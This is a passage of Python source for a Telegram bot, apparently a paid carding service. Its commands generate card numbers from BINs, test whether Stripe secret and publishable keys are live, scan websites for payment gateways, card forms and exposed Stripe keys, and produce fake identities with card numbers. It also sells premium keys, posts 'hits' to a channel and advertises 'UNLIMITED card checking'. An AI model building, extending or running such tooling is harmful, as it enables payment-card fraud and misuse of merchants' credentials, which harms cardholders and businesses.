        card_len = 15 if is_amex else 16
        display_prefix = prefix + "x" * (card_len - len(prefix))
        if count > 50:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"generated_cards_{timestamp}.txt"
            with open(filename, 'w', encoding='utf-8') as f:
                for card in cards:
                    f.write(f"{card}\n")
            caption = f"""~~~~~~~~~~~~~~
     Card Generator  
~~~~~~~~~~~~~~
🔢 BIN: <code>{prefix}</code>
📊 Cards: <code>{len(cards)}</code>
💳 {brand or '─'}  
📝 {bin_type or '─'}
💡 {level or '─'}
🏦 {bank or '─'}
{flag} {country or '─'}
~~~~~~~~~~~~~~
💡 @im_porto"""
            with open(filename, 'rb') as f:
                tele_bot.send_document(user_id, f, caption=premium_emoji(caption))
            try:
                os.remove(filename)
            except:
                pass
            tele_bot.delete_message(status_msg.chat.id, status_msg.message_id)
            return
        cards_text = "\n".join(f"<code>{c}</code>" for c in cards)
        result = f"""~~~~~~~~~~~~~~
     Card Generator  
~~~~~~~~~~~~~~
🔢 BIN: <code>{display_prefix}</code>
📊 Cards: <code>{len(cards)}/{count}</code>
{cards_text}
~~~~~~~~~~~~~~
💳 {brand or '─'}  
📝 {bin_type or '─'}
💡 {level or '─'}
🏦 {bank or '─'}
{flag} {country or '─'}
~~~~~~~~~~~~~~
💡 @im_porto"""
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(result))
    except Exception as e:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['sk'])
@safe_handler
def stripe_key_check(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    try:
        key = message.text.split()[1].strip()
        if not key.startswith(('pk_live_', 'pk_test_', 'sk_live_', 'sk_test_')):
            tele_bot.reply_to(message, premium_emoji("❌ Invalid Stripe Key!"))
            return
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Checking Stripe Key..."))
        run_async(stripe_key_check_async(key, status_msg))
    except:
        tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/sk &lt;Stripe_Key&gt;</code>"))

async def stripe_key_check_async(key, status_msg):
    try:
        t0 = time.time()
        if key.startswith(('sk_live_', 'sk_test_')):
            key_type = "SECRET LIVE " if key.startswith('sk_live_') else "SECRET TEST "
        else:
            key_type = "LIVE " if key.startswith('pk_live_') else "TEST "
        headers = {
            "Accept": "application/json",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "Mozilla/5.0 (Linux; Android 13; SM-S908B) AppleWebKit/537.36"
        }
        data = {"key": key}
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.post("https://api.stripe.com/v1/payment_methods", headers=headers, data=data) as resp:
                status_code = resp.status
                elapsed_ms = round((time.time() - t0) * 1000)
                try:
                    body = await resp.json()
                except:
                    body = {}
                error_msg = body.get('error', {}).get('message', '') if isinstance(body, dict) else ''
                if resp.status == 200:
                    status_icon = "✅"
                    status_label = "VALID"
                    details = f"  • Key is accepted by Stripe API\n  • Can be used for token creation\n  • Ready for checkout integration"
                elif resp.status == 401:
                    error_lower = error_msg.lower()
                    if "invalid api key" in error_lower:
                        status_icon = "❌"
                        status_label = "INVALID"
                        details = f"  • Reason: Invalid API Key"
                    elif "platform" in error_lower or "account" in error_lower:
                        status_icon = "⚠️"
                        status_label = "VALID (Account Mismatch)"
                        details = f"  • Key format is correct\n  • Needs <code>_stripe_account</code> header\n  • Error: {error_msg[:80]}"
                    else:
                        status_icon = "❌"
                        status_label = "AUTH ERROR"
                        details = f"  • Reason: {error_msg[:80] or 'Auth error'}"
                elif resp.status == 429:
                    status_icon = "⚠️"
                    status_label = "RATE LIMITED"
                    details = f"  • Reason: Too many requests (429)"
                else:
                    status_icon = "❌"
                    status_label = "UNKNOWN"
                    details = f"  • Reason: Unexpected status {status_code}"
        result = f"""~~~~~~~~~~~~~~
    SK Checker
~~~~~~~~~~~~~~
  {status_icon} <b>{status_label}</b>
~~~~~~~~~~~~~~
🔑 Key: <code>{key}</code>
📋 Type: <b>{key_type}</b>
📡 API: <code>{status_code}</code>
⏱️ Time: <code>{elapsed_ms}ms</code>
{details}
~~~~~~~~~~~~~~
💡 @im_porto"""
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(result))
    except asyncio.TimeoutError:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji("❌ Request timed out (15s)"))
    except Exception as e:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['scg'])
@safe_handler
def site_check(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    try:
        url = message.text.split()[1].strip()
        if not url.startswith('http'):
            url = f'https://{url}'
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔍 Scanning <code>{url}</code>..."))
        run_async(site_check_scan_async(url, status_msg))
    except:
        tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/scg &lt;URL&gt;</code>"))

async def site_check_scan_async(url, status_msg):
    try:
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate",
            "Upgrade-Insecure-Requests": "1",
            "DNT": "1",
            "Connection": "keep-alive"
        }
        timeout = aiohttp.ClientTimeout(total=30)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url, headers=headers, ssl=False, allow_redirects=True) as resp:
                html = await resp.text()
                final_url = str(resp.url)
        site_display = final_url.replace('https://', '').replace('http://', '')
        gateways = []
        if 'stripe' in html.lower():
            gateways.append('Stripe')
        if 'shopify' in html.lower() or 'myshopify' in html.lower():
            gateways.append('Shopify')
        if 'paypal' in html.lower():
            gateways.append('PayPal')
        if 'checkout' in html.lower():
            gateways.append('Checkout')
        if 'pay' in html.lower():
            gateways.append('Pay')
        if not gateways:
            gateways = ['Unknown']
        cms_list = []
        if 'wp-content' in html or 'wordpress' in html.lower():
            cms_list.append('WordPress')
        if 'shopify' in html.lower() or 'myshopify' in html.lower():
            cms_list.append('Shopify')
        if 'drupal' in html.lower():
            cms_list.append('Drupal')
        if 'joomla' in html.lower():
            cms_list.append('Joomla')
        if 'magento' in html.lower():
            cms_list.append('Magento')
        if not cms_list:
            cms_list = ['Unknown']
        has_card = 'card' in html.lower() and ('number' in html.lower() or 'cvv' in html.lower())
        keys = {}
        stripe_keys = re.findall(r'pk_(live|test)_[a-zA-Z0-9]+', html)
        if stripe_keys:
            keys['Stripe'] = stripe_keys[:3]
        result = f"""~~~~~~~~~~~~~~
    Site Checker  
~~~~~~~~~~~~~~
🌐 <b>URL:</b> <code>{site_display}</code>
📡 <b>Status:</b> <code>{resp.status}</code>
🔌 <b>Gateways:</b> {', '.join(gateways)}
💡 <b>CMS:</b> {', '.join(cms_list)}
💳 <b>Card Form:</b> {'✅ Yes' if has_card else '❌ No'}
~~~~~~~~~~~~~~
🔑 <b>Keys Found:</b>
{chr(10).join([f'{k}: <code>{v[0][:30]}</code>' for k, v in keys.items()]) if keys else '  ❌ None found'}
~~~~~~~~~~~~~~
💡 <b>Server:</b> <code>{resp.headers.get('Server', 'N/A')}</code>
💡 Made By @im_porto"""
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(result))
    except asyncio.TimeoutError:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Timeout while scanning <code>{url}</code>"))
    except aiohttp.ClientConnectorError:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Can't connect to <code>{url}</code>"))
    except Exception as e:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['fake'])
@safe_handler
def fake_data(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    try:
        country_code = message.text.split()[1].strip().lower()
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Generating fake data for <code>{country_code}</code>..."))
        run_async(fake_data_async(country_code, status_msg))
    except:
        tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/fake &lt;country_code&gt;</code>"))

async def fake_data_async(country_code, status_msg):
    country_map = {
        'us': 'english-united-states', 'gb': 'english-united-kingdom', 'eg': 'arabic-egypt',
        'fr': 'french-france', 'de': 'german-germany', 'it': 'italian-italy',
        'es': 'spanish-spain', 'ru': 'russian-russia', 'cn': 'chinese-china',
        'jp': 'japanese-japan', 'in': 'hindi-india', 'br': 'portuguese-brazil',
        'sa': 'arabic-saudi-arabia', 'ae': 'arabic-united-arab-emirates',
        'dz': 'arabic-algeria', 'ma': 'arabic-morocco', 'tn': 'arabic-tunisia',
        'ly': 'arabic-libya', 'sd': 'arabic-sudan', 'ps': 'arabic-palestine',
        'jo': 'arabic-jordan', 'lb': 'arabic-lebanon', 'kw': 'arabic-kuwait',
        'qa': 'arabic-qatar', 'bh': 'arabic-bahrain', 'om': 'arabic-oman',
        'ye': 'arabic-yemen', 'iq': 'arabic-iraq', 'sy': 'arabic-syria',
        'tr': 'turkish-turkey', 'pk': 'urdu-pakistan', 'bd': 'bengali-bangladesh',
        'ph': 'filipino-philippines', 'id': 'indonesian-indonesia', 'th': 'thai-thailand',
        'vn': 'vietnamese-vietnam', 'kr': 'korean-south-korea', 'tw': 'chinese-taiwan',
        'hk': 'chinese-hong-kong', 'mx': 'spanish-mexico', 'ar': 'spanish-argentina',
        'cl': 'spanish-chile', 'co': 'spanish-colombia', 'pe': 'spanish-peru',
        've': 'spanish-venezuela', 'nl': 'dutch-netherlands', 'be': 'french-belgium',
        'ch': 'german-switzerland', 'at': 'german-austria', 'se': 'swedish-sweden',
        'no': 'norwegian-norway', 'dk': 'danish-denmark', 'fi': 'finnish-finland',
        'pl': 'polish-poland', 'cz': 'czech-czech-republic', 'hu': 'hungarian-hungary',
        'ro': 'romanian-romania', 'bg': 'bulgarian-bulgaria', 'gr': 'greek-greece',
        'pt': 'portuguese-portugal', 'il': 'hebrew-israel', 'za': 'english-south-africa',
        'ng': 'english-nigeria', 'ke': 'english-kenya', 'gh': 'english-ghana',
        'au': 'english-australia', 'nz': 'english-new-zealand', 'ca': 'english-canada'
    }
    country_param = country_map.get(country_code, 'english-united-states')
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        headers = {'Accept': 'application/json', 'User-Agent': 'Mozilla/5.0'}
        async with aiohttp.ClientSession(timeout=timeout, headers=headers) as session:
            async with session.get(f"https://api.namefake.com/{country_param}/") as resp:
                if resp.status != 200:
                    safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ API Error: {resp.status}"))
                    return
                text = await resp.text()
                try:
                    data = json.loads(text)
                except:
                    safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ JSON Parse Error"))
                    return
                if not data:
                    safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ No data found"))
                    return
                name = data.get('name', 'N/A')
                address = data.get('address', 'N/A')
                latitude = data.get('latitude', 'N/A')
                longitude = data.get('longitude', 'N/A')
                maiden_name = data.get('maiden_name', 'N/A')
                birth_data = data.get('birth_data', 'N/A')
                phone_h = data.get('phone_h', 'N/A')
                phone_w = data.get('phone_w', 'N/A')
                email_u = data.get('email_u', 'N/A')
                email_d = data.get('email_d', 'N/A')
                username = data.get('username', 'N/A')
                password = data.get('password', 'N/A')
                domain = data.get('domain', 'N/A')
                useragent = data.get('useragent', 'N/A')
                ipv4 = data.get('ipv4', 'N/A')
                macaddress = data.get('macaddress', 'N/A')
                plasticcard = data.get('plasticcard', 'N/A')
                cardexpir = data.get('cardexpir', 'N/A')
                company = data.get('company', 'N/A')
                color = data.get('color', 'N/A')
                height = data.get('height', 'N/A')
                weight = data.get('weight', 'N/A')
                blood = data.get('blood', 'N/A')
                eye = data.get('eye', 'N/A')
                hair = data.get('hair', 'N/A')
                sport = data.get('sport', 'N/A')
                email = f"{email_u}@{email_d}" if email_u != 'N/A' and email_d != 'N/A' else 'N/A'
                flag = get_flag(country_code.upper())
                country_name = country_code.upper()
                try:
                    async with session.get(f"https://restcountries.com/v3.1/alpha/{country_code.upper()}") as resp2:
                        if resp2.status == 200:
                            country_data = await resp2.json()
                            if country_data and isinstance(country_data, list) and len(country_data) > 0:
                                country_name = country_data[0].get('name', {}).get('common', country_code.upper())
                except:
                    pass
                result = f"""~~~~~~~~~~~~~~
     Fake Data Generator  
~~~~~~~~~~~~~~
💡 <b>Name</b> → <code>{name}</code>
💡 <b>Maiden Name</b> → <code>{maiden_name}</code>
💡 <b>Email</b> → <code>{email}</code>
💡 <b>Home Phone</b> → <code>{phone_h}</code>
💡 <b>Work Phone</b> → <code>{phone_w}</code>
💡 <b>Address</b> → <code>{address}</code>
💡 <b>Country</b> → <code>{country_name}</code> {flag}
💡 <b>Coordinates</b> → <code>{latitude}, {longitude}</code>
💡 <b>Username</b> → <code>{username}</code>
💡 <b>Password</b> → <code>{password}</code>
💡 <b>Domain</b> → <code>{domain}</code>
💡 <b>Plastic Card</b> → <code>{plasticcard}</code>
💡 <b>Card Expiry</b> → <code>{cardexpir}</code>
💡 <b>Company</b> → <code>{company}</code>
💡 <b>Color</b> → <code>{color}</code>
💡 <b>Height</b> → <code>{height} cm</code>
💡 <b>Weight</b> → <code>{weight} kg</code>
💡 <b>Blood Type</b> → <code>{blood}</code>
💡 <b>Eye Color</b> → <code>{eye}</code>
💡 <b>Hair</b> → <code>{hair}</code>
💡 <b>User Agent</b> → <code>{useragent[:80]}...</code>
💡 <b>IP Address</b> → <code>{ipv4}</code>
💡 <b>Mac Address</b> → <code>{macaddress}</code>
💡 <b>Birth Data</b> → <code>{birth_data}</code>
💡 <b>Sport</b> → <code>{sport}</code>
~~~~~~~~~~~~~~"""
                safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(result))
    except asyncio.TimeoutError:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Timeout"))
    except Exception as e:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['ip'])
@safe_handler
def ip_lookup(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    try:
        data = message.text[4:].strip()
        ip_pattern = r'((25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)'
        ip_match = re.search(ip_pattern, data)
        if not ip_match:
            tele_bot.reply_to(message, premium_emoji("❌ Invalid IP Address!"))
            return
        ip_address = ip_match.group(0)
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Looking up <code>{ip_address}</code>..."))
        run_async(ip_lookup_async(ip_address, status_msg))
    except:
        tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/ip &lt;IP_Address&gt;</code>"))

async def ip_lookup_async(ip_address, status_msg):
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f"https://ipinfo.io/{ip_address}/json") as resp:
                if resp.status != 200:
                    safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Failed to lookup <code>{ip_address}</code>"))
                    return
                data = await resp.json()
                if not data or 'ip' not in data:
                    safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ IP Data wasn't Found!"))
                    return
                ip = data.get('ip', 'N/A')
                hostname = data.get('hostname', 'N/A')
                city = data.get('city', 'N/A')
                region = data.get('region', 'N/A')
                country_code = data.get('country', 'N/A')
                loc = data.get('loc', 'N/A')
                org = data.get('org', 'N/A')
                postal = data.get('postal', 'N/A')
                timezone = data.get('timezone', 'N/A')
                anycast = data.get('anycast', False)
                loc_parts = loc.split(',') if loc != 'N/A' else ['N/A', 'N/A']
                lat = loc_parts[0] if len(loc_parts) > 0 else 'N/A'
                lon = loc_parts[1] if len(loc_parts) > 1 else 'N/A'
                country_name = country_code
                try:
                    async with session.get(f"https://restcountries.com/v3.1/alpha/{country_code}") as resp2:
                        if resp2.status == 200:
                            country_data = await resp2.json()
                            country_name = country_data[0].get('name', {}).get('common', country_code)
                except:
                    pass
                asn = org.split(' ')[0] if org != 'N/A' and org.startswith('AS') else org
                flag = get_flag(country_code)
                result = f"""~~~~~~~~~~~~~~
     IP Lookup  
~~~~~~~~~~~~~~
💡 <b>IP</b> → <code>{ip}</code>
💡 <b>Hostname</b> → <code>{hostname}</code>
💡 <b>ASN</b> → <code>{asn}</code>
💡 <b>Organization</b> → <code>{org}</code>
~~~~~~~~~~~~~~
💡 <b>City</b> → <code>{city}</code>
💡 <b>State</b> → <code>{region}</code>
💡 <b>Postal Code</b> → <code>{postal}</code>
💡 <b>Country</b> → <code>{country_name}</code> {flag}
📍 <b>Coordinates</b> → <code>{lat}, {lon}</code>
~~~~~~~~~~~~~~
⏱️ <b>Timezone</b> → <code>{timezone}</code>
🔄 <b>Anycast</b> → {'✅ Yes' if anycast else '❌ No'}
~~~~~~~~~~~~~~
💡 Made By @im_porto"""
                safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(result))
    except asyncio.TimeoutError:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Timeout"))
    except Exception as e:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['iban'])
@safe_handler
def iban_lookup(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    try:
        data = message.text[6:].strip()
        iban_pattern = r'([A-Z]{2}[ ]?[0-9]{2})(?=(?:[ ]?[A-Z0-9]){9,30}$)((?:[ ]?[A-Z0-9]{3,5}){2,7})([ ]?[A-Z0-9]{1,3})?'
        iban_match = re.search(iban_pattern, data)
        if not iban_match:
            tele_bot.reply_to(message, premium_emoji("❌ Invalid IBAN!"))
            return
        iban = iban_match.group(0).replace(' ', '')
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Checking <code>{iban}</code>..."))
        run_async(iban_lookup_async(iban, status_msg))
    except:
        tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/iban &lt;IBAN&gt;</code>"))

async def iban_lookup_async(iban, status_msg):
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f"https://openiban.com/validate/{iban}?getBIC=true&validateBankCode=true") as resp:
                if resp.status != 200:
                    safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji("❌ Generic Server Error!"))
                    return
                data = await resp.json()
                if not data.get('valid'):
                    messages = data.get('messages', [])
                    error_msg = ', '.join(messages) if messages else "This IBAN isn't Valid"
                    safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ {error_msg}!"))
                    return
                bank_data = data.get('bankData', {})
                bank_name = bank_data.get('name', 'N/A')
                bank_code = bank_data.get('bankCode', 'N/A')
                bic = bank_data.get('bic', 'N/A')
                messages = ', '.join(data.get('messages', ['Valid IBAN']))
                result = f"""~~~~~~~~~~~~~~
    IBAN Lookup  
~~~~~~~~~~~~~~
💡 <b>IBAN</b> → <code>{iban}</code>
💡 <b>Messages</b> → <i>{messages}</i>
~~~~~~~~~~~~~~
🏦 <b>Bank</b> → <i>{bank_name}</i>
🔢 <b>Bank Code</b> → <i>{bank_code}</i>
🔑 <b>BIC</b> → <i>{bic}</i>
~~~~~~~~~~~~~~"""
                safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(result))
    except asyncio.TimeoutError:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji("❌ Timeout"))
    except Exception as e:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['redeem'])
@safe_handler
def redeem_key(message):
    user_id = message.from_user.id
    try:
        parts = message.text.split()
        if len(parts) != 2:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/redeem Key</code>"))
            return
        key = parts[1].upper()
        run_async(redeem_key_async(message, user_id, key))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

async def redeem_key_async(message, user_id, key):
    keys_data = await load_keys()
    if key not in keys_data:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid Key!"))
        return
    key_data = keys_data[key]
    if key_data.get('type') == 'time_limit':
        expiry = datetime.fromisoformat(key_data['expiry'])
        current_date = datetime.now()
        if current_date > expiry:
            tele_bot.reply_to(message, premium_emoji("❌ This key has EXPIRED!"))
            return
        if key_data['used_count'] >= key_data['user_limit']:
            tele_bot.reply_to(message, premium_emoji(f"❌ This key has reached its limit"))
            return
        user_id_str = str(user_id)
        if user_id_str in key_data['used_by']:
            tele_bot.reply_to(message, premium_emoji("❌ You have already used this key!"))
            return
        if is_premium(user_id):
            tele_bot.reply_to(message, premium_emoji("❌ You already have premium access!"))
            return
        add_premium_user_sync(user_id)
        key_data['used_count'] += 1
        key_data['used_by'].append(user_id_str)
        key_data['used_at'] = current_date.isoformat()
        keys_data[key] = key_data
        await save_keys(keys_data)
        hours_display = key_data['hours']
        days_display = f"{hours_display} hours" if hours_display < 24 else f"{hours_display // 24} days"
        tele_bot.reply_to(message, premium_emoji(f"""🎉 Congratulations!
⭐ VIP Access Activated! 📅 Duration: {days_display}
"""))

@tele_bot.message_handler(commands=['genkeys'])
@safe_handler
def genkeys_command(message):
    if message.from_user.id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    try:
        parts = message.text.split()
        if len(parts) != 4:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/genkeys amount hours user_limit</code>"))
            return
        amount = int(parts[1])
        hours = int(parts[2])
        user_limit = int(parts[3])
        run_async(genkeys_async(message, amount, hours, user_limit))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

async def genkeys_async(message, amount, hours, user_limit):
    keys_data = await load_keys()
    generated_keys = []
    created_at = datetime.now()
    for _ in range(amount):
        key = generate_key()
        expiry_time = created_at + timedelta(hours=hours)
        keys_data[key] = {
            'type': 'time_limit',
            'hours': hours,
            'expiry': expiry_time.isoformat(),
            'user_limit': user_limit,
            'used_count': 0,
            'used_by': [],
            'created_at': created_at.isoformat(),
            'created_by': message.from_user.id
        }
        generated_keys.append(key)
    await save_keys(keys_data)
    days_display = f"{hours} hours" if hours < 24 else f"{hours // 24} days"
    keys_text = ""
    for idx, key in enumerate(generated_keys, 1):
        keys_text += f"""
├ <code>{key}</code>"""
    tele_bot.reply_to(message, premium_emoji(f"""⭐ <b>Keys Generated</b>   (x{amount})   
────────────────
    {keys_text}
└ 📅 Period: {days_display}
           └ 👥 Users: {user_limit}
      
✅ Use <code>/redeem Key</code> to redeem"""))

@tele_bot.message_handler(commands=['sethits'])
@safe_handler
def set_hits_channel(message):
    if message.from_user.id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    try:
        global HITS_CHANNEL_ID
        HITS_CHANNEL_ID = int(message.text.split()[1])
        tele_bot.reply_to(message, premium_emoji(f"✅ Hits channel set to: <code>{HITS_CHANNEL_ID}</code>"))
    except:
        tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/sethits -1001234567890</code>"))

@tele_bot.message_handler(commands=['hits'])
@safe_handler
def toggle_hits(message):
    if message.from_user.id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    global HITS_CHANNEL_ID
    if HITS_CHANNEL_ID == 0:
        tele_bot.reply_to(message, premium_emoji("❌ Hits channel not set. Use /sethits"))
        return
    if HITS_CHANNEL_ID < 0:
        HITS_CHANNEL_ID = abs(HITS_CHANNEL_ID)
        tele_bot.reply_to(message, premium_emoji("❌ Hits Channel Turned Off"))
    else:
        HITS_CHANNEL_ID = -abs(HITS_CHANNEL_ID)
        tele_bot.reply_to(message, premium_emoji("✅ Hits Channel Turned On"))

@tele_bot.message_handler(commands=['setfilter'])
@safe_handler
def set_filter_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    try:
        parts = message.text.split(maxsplit=3)
        if len(parts) < 4:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/setfilter gateway min-max \"Filter Name\"</code>\n\nExample:\n<code>/setfilter shopify_global 0-10 💰 Less than $10</code>"))
            return
        gateway = parts[1]
        range_str = parts[2]
        name = parts[3].strip()
        if '-' not in range_str:
            tele_bot.reply_to(message, premium_emoji("❌ Invalid range! Use: min-max"))
            return
        min_val, max_val = map(float, range_str.split('-'))
        run_async(set_filter_async(message, gateway, min_val, max_val, name))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

async def set_filter_async(message, gateway, min_val, max_val, name):
    filters = await load_price_filters()
    if gateway not in filters:
        filters[gateway] = []
    filters[gateway].append({"name": name, "min": min_val, "max": max_val})
    await save_price_filters(filters)
    tele_bot.reply_to(message, premium_emoji(f"✅ Filter added: {name}\n💰 {min_val:.0f} - {max_val:.0f}"))

@tele_bot.message_handler(commands=['listfilters'])
@safe_handler
def list_filters_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    run_async(list_filters_async(message))

async def list_filters_async(message):
    filters = await load_price_filters()
    if not filters:
        tele_bot.reply_to(message, premium_emoji("📭 No filters found."))
        return
    text = premium_emoji("🔧 <b>Price Filters</b>\n\n")
    for gateway, gateway_filters in filters.items():
        text += premium_emoji(f"🛒 <b>{gateway.upper()}</b>\n")
        for i, f in enumerate(gateway_filters, 1):
            text += premium_emoji(f"   {i}. {f['name']} ({f['min']:.0f}-{f['max']:.0f})\n")
        text += "\n"
    tele_bot.reply_to(message, premium_emoji(text))

@tele_bot.message_handler(commands=['removefilter'])
@safe_handler
def remove_filter_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    try:
        parts = message.text.split()
        if len(parts) != 3:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/removefilter gateway number</code>\n\nExample:\n<code>/removefilter shopify_global 2</code>"))
            return
        gateway = parts[1].lower()
        filter_num = int(parts[2]) - 1
        run_async(remove_filter_async(message, gateway, filter_num))
    except ValueError:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid filter number!"))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

async def remove_filter_async(message, gateway, filter_num):
    filters = await load_price_filters()
    if gateway not in filters:
        tele_bot.reply_to(message, premium_emoji(f"❌ No filters for {gateway.upper()}!"))
        return
    if filter_num < 0 or filter_num >= len(filters[gateway]):
        tele_bot.reply_to(message, premium_emoji(f"❌ Invalid filter number! Use 1-{len(filters[gateway])}"))
        return
    removed = filters[gateway].pop(filter_num)
    await save_price_filters(filters)
    tele_bot.reply_to(message, premium_emoji(f"✅ Filter removed:\n├ 📌 {removed['name']}\n└ 💰 {removed['min']:.0f}-{removed['max']:.0f}"))

@tele_bot.message_handler(commands=['addsub'])
@safe_handler
def add_subscription_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    try:
        parts = message.text.split()
        if len(parts) != 4:
            tele_bot.reply_to(message, premium_emoji("""📝 Usage: <code>/addsub user_id plan days</code>

<b>Available Plans:</b>
├ daily → 1 day
├ weekly → 7 days  
└ monthly → 30 days

<b>Examples:</b>
<code>/addsub 5621614605 daily 1</code>
<code>/addsub 5621614605 weekly 7</code>
<code>/addsub 5621614605 monthly 30</code>"""))
            return
        target_id = int(parts[1])
        plan_key = parts[2].lower()
        days = int(parts[3])
        if plan_key not in PLANS:
            tele_bot.reply_to(message, premium_emoji(f"❌ Invalid plan! Available: {', '.join(PLANS.keys())}"))
            return
        if days <= 0:
            tele_bot.reply_to(message, premium_emoji("❌ Days must be greater than 0!"))
            return
        success = activate_subscription(target_id, plan_key, days)
        if not success:
            tele_bot.reply_to(message, premium_emoji("❌ Failed to activate subscription!"))
            return
        plan = PLANS[plan_key]
        expiry = datetime.now() + timedelta(days=days)
        tele_bot.reply_to(message, premium_emoji(f"""✅ <b>Subscription Activated!</b>

👤 User: <code>{target_id}</code>
📌 Plan: {plan['name']}
📅 Duration: {days} day(s)
⏱️ Expires: {expiry.strftime('%Y-%m-%d %H:%M')}

🔓 User now has <b>UNLIMITED</b> card checking!"""))
        try:
            tele_bot.send_message(target_id, premium_emoji(f"""🎉 <b>Subscription Activated!</b>

✅ Plan: {plan['name']}
📅 Duration: {days} day(s)
⏱️ Expires: {expiry.strftime('%Y-%m-%d %H:%M')}

🔓 You now have <b>UNLIMITED</b> card checking!
💡 Use /chk or /cc to check cards for free!

📊 Use /mysub to check your subscription status."""))
        except:
            pass
    except ValueError:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid user ID or days!"))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['removesub'])
